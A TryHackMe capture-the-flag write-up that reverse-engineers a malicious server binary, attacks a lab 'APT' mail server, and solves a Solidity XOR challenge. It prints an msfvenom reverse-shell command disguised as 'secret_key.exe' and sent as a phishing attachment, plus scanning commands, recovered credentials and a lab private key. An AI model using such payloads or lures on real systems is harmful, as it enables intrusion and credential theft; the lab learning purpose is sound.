room level: Hard room

[link](https://tryhackme.com/room/hackback)
room 


192.168.134.90
ATTACKER_IP

# Task 1

You have just been handed a machine by a disgruntled colleague

His machine has been very slow and crashed multiple times

Can you use your cyber sleuthing skills and know how to get to the bottom of the machine's performance issue?

Are there any credentials present on the suspicious file? If yes, what is the username/email? What is the password?


### Useful commands:

note: everything I would run in a terminal on linux, I try to do in powershell on windows, so all these commands will be in powershell (unless stated otherwise)

`gal` - saving grace

linux `grep` -> powershell `sls`

`sls '<search_string>' -Context 3`


### IDA

we found C:\simpleServer.exe, which looks sus. We will inspect it in IDA (we have IDA Freeware 8.4)

from reading IDA view, we can clearly see it is some server, which waits for a connection and waits to receive commands...

```
# it wants this symbol file, which we don't have
PDB File Name : C:\Users\User\source\repos\testing_cry\x64\Release\testing_cry.pdb
```

first time IDA here, so I had to figure stuff out

very interesting for us are "subviews":

View -> Open subviews -> Strings (or Functions also)

you can also do this with shift + F12

```
C:\\Users\\User\\source\\repos\\testing_cry\\x64\\Release\\testing_cry.pdb

net user > C:\\Users\\User\\info.txt

.rdata:00000001400034F8 ; const char aEmail[]
.rdata:00000001400034F8 aEmail          db 'email',0            ; DATA XREF: sub_140001500:loc_140001544↑o
```

so we can see the server wants to execute some commands


we ask AI how to execute commands on a remote server in PS and get to testing...

```powershell
$client = New-Object System.Net.Sockets.TcpClient
$client.Connect("localhost", 1337)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)
# send a command
$writer.WriteLine("<input command>")
$writer.Flush()
```

we got a list of commands from IDA, and can try them one by one...

note: we can do this because it is a CTF, so we can run simpleServer.exe, but in a real scenario, we would think twice before running a 100% malicious executable...

commands:
 - email
 - encrypt
 - decrypt
 - get, auth
 - mining, delay, wait, kill (we won't run these to be safe)

```
$client = New-Object System.Net.Sockets.TcpClient
$client.Connect("localhost", 1337)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)
# send a command
$writer.WriteLine("email")
$writer.Flush()
```

```
Initializing Winsock...
Waiting for incoming connections...
Connection accepted
Received command: 'email
'
Received command: 'email'
Mapped command number: 2
Getaddrinfo failed with error: 11001
Getaddrinfo failed with error: 11001
Command: email
```

I cannot copy from the machine, it just does not work today...

decrypt
 - gives us a long "random string", which we can't decrypt for now

email
 - does not run, gives us an error


in IDA's strings we find these weird values:

```
g`ww|g`dwv+ljf

umlvm`wEg`ww|g`dwv+ljf

4hQm6I66qME}5w$
```

if we look at how it works with the first 2 values, it loads them and then calls sub_140001640

```
lea     rax, aGWwGDwvLjf ; "g`ww|g`dwv+ljf"
mov     [rsp+248h+var_220], rax
mov     r8d, 100h
lea     rdx, [rsp+248h+var_208]
mov     rcx, [rsp+248h+var_220]
call    sub_140001640
```

then it does a similar thing with the third value, but after that it calls sub_1400012C0 instead

if we follow the path of the different calls

the sub_1400012C0 does not help us now, but following the path of sub_140001640, we find this line

>xor     eax, 5

a hardcoded value of 5, which we can try to use to decrypt the values

[cyberchef](https://gchq.github.io/CyberChef/#recipe=XOR(%7B'option':'Hex','string':'0x5'%7D,'Standard',false)&input=Z2B3d3xnYGR3ditsamYKCnVtbHZtYHdFZ2B3d3xnYGR3ditsamYKCjRoUW02STY2cU1FfTV3JA)

phisher@berrybears.ioc

1mTh3L33tH@x0r!

I tried x64dbg to get to know how the server works better, but it was much more complicated than IDA, so we will keep it in mind for later, but don't need it now.

editor note: Afterwards, I found a video, where they seem to successfully use x64dbg to get the email and domain [video](https://www.youtube.com/watch?v=zVR0TNxuocU), but it was pretty confusing and I was unable to reproduce that part... at your own risk...


# part 2 - hack the APT box

we put `10.112.159.166 target` to hosts on kali

`rustscan -a target`

PORT      STATE SERVICE       REASON
25/tcp    open  smtp          syn-ack ttl 126
80/tcp    open  http          syn-ack ttl 126
110/tcp   open  pop3          syn-ack ttl 126
135/tcp   open  msrpc         syn-ack ttl 126
139/tcp   open  netbios-ssn   syn-ack ttl 126
143/tcp   open  imap          syn-ack ttl 126
443/tcp   open  https         syn-ack ttl 126
445/tcp   open  microsoft-ds  syn-ack ttl 126
587/tcp   open  submission    syn-ack ttl 126
3306/tcp  open  mysql         syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
5985/tcp  open  wsman         syn-ack ttl 126
7680/tcp  open  pando-pub     syn-ack ttl 126
47001/tcp open  winrm         syn-ack ttl 126
49664/tcp open  unknown       syn-ack ttl 126
49665/tcp open  unknown       syn-ack ttl 126
49666/tcp open  unknown       syn-ack ttl 126
49667/tcp open  unknown       syn-ack ttl 126
49668/tcp open  unknown       syn-ack ttl 126
49669/tcp open  unknown       syn-ack ttl 126
49671/tcp open  unknown       syn-ack ttl 126
49675/tcp open  unknown       syn-ack ttl 126


`dirsearch -u http://target`

```
[10:33:11] 200 -    2KB - /cgi-bin/printenv.pl
[10:33:13] 301 -   324B - /mail  ->  http://target/mail/
[10:33:12] 200 -    4KB - /index.php/login/
[10:33:18] 200 -   773B - /Webalizer/
[10:33:18] 200 -   765B - /xampp/ 
```

the printenv.pl

we learn quite some stuff:

```
MIBDIRS="C:/xampp/php/extras/mibs"
MYSQL_HOME="\xampp\mysql\bin"
OPENSSL_CONF="C:/xampp/apache/bin/openssl.cnf"
PATH="C:\Python312\Scripts\;C:\Python312\;C:\Windows\system32;C:\Windows;C:\Windows\System32\Wbem;C:\Windows\System32\WindowsPowerShell\v1.0\;C:\Windows\System32\OpenSSH\;C:\Program Files\Amazon\cfn-bootstrap\;C:\ProgramData\chocolatey\bin;C:\tools\php83;C:\Windows\system32\config\systemprofile\AppData\Local\Microsoft\WindowsApps"

SCRIPT_FILENAME="C:/xampp/cgi-bin/printenv.pl"
SCRIPT_NAME="/cgi-bin/printenv.pl"
SERVER_ADDR="10.112.159.166"
SERVER_ADMIN="postmaster@localhost"
SERVER_NAME="target"
SERVER_PORT="80"
SERVER_PROTOCOL="HTTP/1.1"
SERVER_SIGNATURE="<address>Apache/2.4.53 (Win64) OpenSSL/1.1.1n PHP/7.4.29 Server at target Port 80</address>\n"
SERVER_SOFTWARE="Apache/2.4.53 (Win64) OpenSSL/1.1.1n PHP/7.4.29"
```

if we go to the login, we see a ransomware message...

We do not feel particularly threateaned, so let's go further

http://target/mail/

probably most interesting for us, as we have the login

phisher@berrybears.ioc

1mTh3L33tH@x0r!

we have 1 email:

```
boss@berrybears.ioc (July 31, 2024 6:49 PM)
To: phisher@berrybears.ioc


Listen, we need the wallet key from that last gig. The cash is piling up, and we gotta move it fast before it gets too hot.

You got the key, right? Send it over pronto.
```

phisher's response was:

```
Yo Boss,

Chill, I got you. Key's safe with me, but let's be smart about this. I'll send it through our usual secure drop. Don't wanna leave any traces, you know the drill.
```

secure drop, okay...

let me see the "unknown services"

`nmap -sC -sV -p 49664-49675 target`

and let's also look at webalizer and xampp

with gobuster + dirsearch, we find only /xampp/.version, which shows 7.4.29

but if we change to a bigger wordlist, we find more things...

`gobuster dir -u http://target/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`

especially, we find http://target/rc

nmap finished with:

PORT      STATE  SERVICE VERSION
49664/tcp open   msrpc   Microsoft Windows RPC
49665/tcp open   msrpc   Microsoft Windows RPC
49666/tcp open   msrpc   Microsoft Windows RPC
49667/tcp open   msrpc   Microsoft Windows RPC
49668/tcp open   msrpc   Microsoft Windows RPC
49669/tcp open   msrpc   Microsoft Windows RPC
49670/tcp closed unknown
49671/tcp open   msrpc   Microsoft Windows RPC
49672/tcp closed unknown
49673/tcp closed unknown
49674/tcp closed unknown
49675/tcp open   msrpc   Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

RPC, okay. Not super interesting, we can take a look at other things first

### rc

`http://target/rc/` and login with our creds

we can also access the server installer config at `http://target/rc/installer/?_step=1`

on the installer config, we find the key:

rcmail-!24ByteDESkey*Str

also we find database username and pass

database name: roundcubemail
user: rc  
pass: VerySafe123!

`mysql -h target -P 3306 -u rc -p'VerySafe123!' --skip-ssl roundcubemail`  
ERROR 1045 (28000): Access denied for user 'rc'@'ip-my-attacker-ip.my-vpn-region' (using password: YES)

well, that's a dead end then....

### the idea...

the room theme suggests we shall phish the phishers... 

"How about you try to provide this APT group with a taste of their own medicine? It's time for a Hack Back."

Tryhackme's echo AI helper is super against this, which means it is a good idea to try it.

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.134.90 LPORT=7777 -f exe -o secret_key.exe`

we send it with 

"hey boss the key is in the attachment"

and wait...

Boss replies:

"Let me have a look!"

...

...

...

OMG, we get a connection!!!

we need to not lose this, as there is likely just 1 chance for this. A single wrong cat or ls, which freezes the machine, or a ctrl+c will make us lose access.

we grab root flag and also "sosmartcontract.sol", as it will be important for the next part


```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

contract Challenge {

    bool public you_solved_it = false;

    constructor() {
 

    }


function decode(bytes memory data, uint8 key) public pure returns (bytes memory) { bytes memory result = new bytes(data.length); for (uint256 i = 0; i < data.length; i++) { result[i] = bytes1(uint8(data[i]) ^ key); } return result; }
    
    function authentication(string memory data) external returns(bool out){
          
          bytes memory strBytes = bytes(data);
          
          if( keccak256("ZI^ZI^U_MJI") == keccak256(decode(strBytes ,44))) {
            you_solved_it = true;  
            return true;
        }
        return false;
    }

   

     function isSolved() external view returns (bool) {
           return you_solved_it;
           
    }

}
```

# part 3 - Blockchain challenge

we basically need to solve the challenge in the smart contract, which we found earlier

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

function decode(bytes memory data, uint8 key) public pure returns (bytes memory) {
    bytes memory result = new bytes(data.length);
    for (uint256 i = 0; i < data.length; i++) {
        result[i] = bytes1(uint8(data[i]) ^ key);
    }
    return result;
}

function transfer(string memory data, uint256 amount) external returns (bool out) {
    
    bytes memory strBytes = bytes(data);
    if (keccak256(abi.encodePacked("ZI^ZI^U_MJI")) == keccak256(decode(strBytes, 44))) {
        you_solved_it = true;
        require(balances[owner] >= amount, "Insufficient balance");
        balances[owner] -= amount;
        balances[msg.sender] += amount;
        return true;
    }
    return false;
}
```

decode function is no decoding... it is a simple XOR.

we can simplify the code to:

```
if (keccak256(abi.encodePacked("ZI^ZI^U_MJI")) == keccak256(XOR(INPUT, 44))) {
    we_win = true;
}
```

XOR is its own inverse: if c = a ^ b, then a = c ^ b and b = c ^ a

we know this must be true:


keccak256("ZI^ZI^U_MJI") = keccak256(INPUT ^ 44)

we can forget the keccak256 for now, plus the quotes around the ZI...MJI are not actually in the string, just for clarity

"ZI^ZI^U_MJI" = INPUT ^ 44

INPUT = "ZI^ZI^U_MJI" ^ 44

note: we will XOR without the quotes, so (ZI^ZI^U_MJI, not "ZI^ZI^U_MJI")


[CyberChef](https://gchq.github.io/CyberChef/#recipe=XOR(%7B'option':'Decimal','string':'44'%7D,'Standard',false)&input=WkleWkleVV9NSkk)

INPUT = ververysafe

let's figure out how to send this to the smart contract

I tried to find some info and everything I found was people yeeting it into ChatGPT to write a script... [example writeup - at the end their eth.py](https://blog.michweb.de/2024/06/29/tryhackme-tryhack3m-tricipher-summit-write-up/)

They mainly use Web3 - either in python [docs](https://web3py.readthedocs.io/en/stable/web3.contract.html) or web3.eth.Contract in js [docs](https://web3js.readthedocs.io/en/v1.2.11/web3-eth-contract.html)

I gave all info and this example writeup to DeepSeek and it gave me the python code

```python
from web3 import Web3

RPC = "http://geth:8545"
CONTRACT = "0xf22cB0Ca047e88AC996c17683Cee290518093574"
PRIVATE_KEY = "0x346c69b79bd26da0a6ebcfc8ecb594f0be6a0af604cbb008b150805c6906d950"
ACCOUNT = "0xdcc9b79bf08974F609b083A34578964652e20D1d"

w3 = Web3(Web3.HTTPProvider(RPC))
assert w3.is_connected(), "Not connected"

abi = [
    {
        "inputs": [
            {"internalType": "string", "name": "data", "type": "string"},
            {"internalType": "uint256", "name": "amount", "type": "uint256"}
        ],
        "name": "transfer",
        "outputs": [{"internalType": "bool", "name": "out", "type": "bool"}],
        "stateMutability": "nonpayable",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "isSolved",
        "outputs": [{"internalType": "bool", "name": "", "type": "bool"}],
        "stateMutability": "view",
        "type": "function"
    },
    {
        "inputs": [],
        "name": "getOwnerBalance",
        "outputs": [{"internalType": "uint256", "name": "", "type": "uint256"}],
        "stateMutability": "view",
        "type": "function"
    }
]

contract = w3.eth.contract(address=Web3.to_checksum_address(CONTRACT), abi=abi)

# 1. Check state before
print("Before:", contract.functions.isSolved().call())
print("Owner balance before:", contract.functions.getOwnerBalance().call())

# 2. Build transaction
nonce = w3.eth.get_transaction_count(ACCOUNT)
tx = contract.functions.transfer("ververysafe", 1000).build_transaction({
    "from": ACCOUNT,
    "nonce": nonce,
    "gas": 200000,
    "gasPrice": w3.eth.gas_price,
    "chainId": 31337,
})

# 3. Sign and send
signed = w3.eth.account.sign_transaction(tx, PRIVATE_KEY)
tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
print("Tx hash:", tx_hash.hex())
print("Status:", receipt.status)

# 4. Check state after
print("After:", contract.functions.isSolved().call())
print("Owner balance after:", contract.functions.getOwnerBalance().call())
```

`python3 smart.py`

```
Before: True
Owner balance before: 0
Tx hash: 4c86532ca2f0e8f2e7be89087a37cc5e2560cde4bce43ce754d1a44552b6
Status: 0
After: True
Owner balance after: 0
```

nice, we solved the challenge.

note: for the smart contracts, we can also use `cast` in CLI [cast docs](https://www.getfoundry.sh/cast)

